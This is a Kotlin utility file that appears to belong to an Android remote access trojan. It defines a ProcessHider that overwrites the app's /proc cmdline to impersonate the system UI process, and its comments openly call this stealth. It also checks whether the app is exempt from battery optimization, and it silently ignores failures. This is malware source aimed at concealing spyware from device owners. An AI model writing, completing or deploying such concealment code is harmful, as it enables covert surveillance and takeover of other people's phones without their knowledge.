package com.cyberneurova.rat.utils

import android.app.ActivityManager
import android.content.Context
import android.os.Build
import android.os.Process
import java.io.File
import java.io.FileWriter

object ProcessHider {

    /**
     * Attempts to rename the current process to mimic a system process.
     * This works best on older Android versions or specific OEM skins.
     * On modern Android, this is a "best effort" stealth measure.
     */
    fun attemptProcessRename(targetName: String = "com.android.systemui") {
        try {
            val pid = Process.myPid()
            val procFile = File("/proc/$pid/cmdline")
            
            if (procFile.exists() && procFile.canWrite()) {
                // Clear the file first
                FileWriter(procFile, false).use { writer ->
                    writer.write("")
                }
                
                // Write the new name (null terminated)
                FileWriter(procFile, false).use { writer ->
                    writer.write("$targetName\0")
                }
            }
        } catch (e: Exception) {
            // Ignore failures, as this is a stealth feature
            e.printStackTrace()
        }
    }

    /**
     * Checks if the app is being ignored by battery optimizations.
     * @return true if battery optimization is disabled for this app.
     */
    fun isIgnoringBatteryOptimizations(context: Context): Boolean {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            val powerManager = context.getSystemService(Context.POWER_SERVICE) as android.os.PowerManager
            return powerManager.isIgnoringBatteryOptimizations(context.packageName)
        }
        return true
    }

    /**
     * Gets the current process name.
     */
    fun getCurrentProcessName(): String {
        val pid = Process.myPid()
        val activityManager = /* context.getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager */ null
        // Simplified retrieval
        try {
            val reader = java.io.BufferedReader(java.io.FileReader("/proc/$pid/cmdline"))
            return reader.readLine()?.trim() ?: "unknown"
        } catch (e: Exception) {
            return "unknown"
        }
    }
}
